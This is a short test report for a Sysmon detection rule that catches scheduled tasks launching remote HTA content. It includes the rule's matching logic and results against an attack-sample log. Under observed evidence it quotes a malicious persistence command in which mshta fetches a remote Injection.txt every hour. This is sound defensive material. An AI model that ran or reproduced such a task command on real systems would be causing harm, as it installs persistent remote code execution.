# Rule 12 — Suspicious Scheduled Task Creation Test Report

## Detection
- Rule: Suspicious Scheduled Task Creation Using Remote HTA
- Rule file: windows_sysmon_suspicious_scheduled_task.yml
- MITRE ATT&CK: T1053.005 — Scheduled Task/Job: Scheduled Task
- Severity: High

## Dataset
- File: exec_persist_rundll32_mshta_scheduledtask_sysmon_1_3_11.evtx
- Source: EVTX-ATTACK-SAMPLES
- Provider: Microsoft-Windows-Sysmon
- Event ID: 1

## Test Results
- Total records inspected: 8
- Matching records: 1
- Result: PASS

## Observed Evidence
- Process: C:\Windows\System32\schtasks.exe
- User: IEWIN7\IEUser
- Task name: MSOFFICE_
- Schedule: Every 60 minutes
- Task action: mshta.exe https://hotelesms.com/Injection.txt

## Detection Logic
Detects Sysmon Event ID 1 process creation where Image ends with schtasks.exe and CommandLine contains /Create, /TR, mshta.exe and http.

## False Positive Considerations
- Approved administrative scheduled tasks that launch remote HTA content
- Authorized software deployment or maintenance scripts

## Limitations
The event confirms a scheduled-task creation command. It does not independently prove that the task executed successfully or that the remote content was malicious.

## Conclusion
The detection logic matched one observed scheduled-task creation event in the dataset. Dataset test status: PASS.
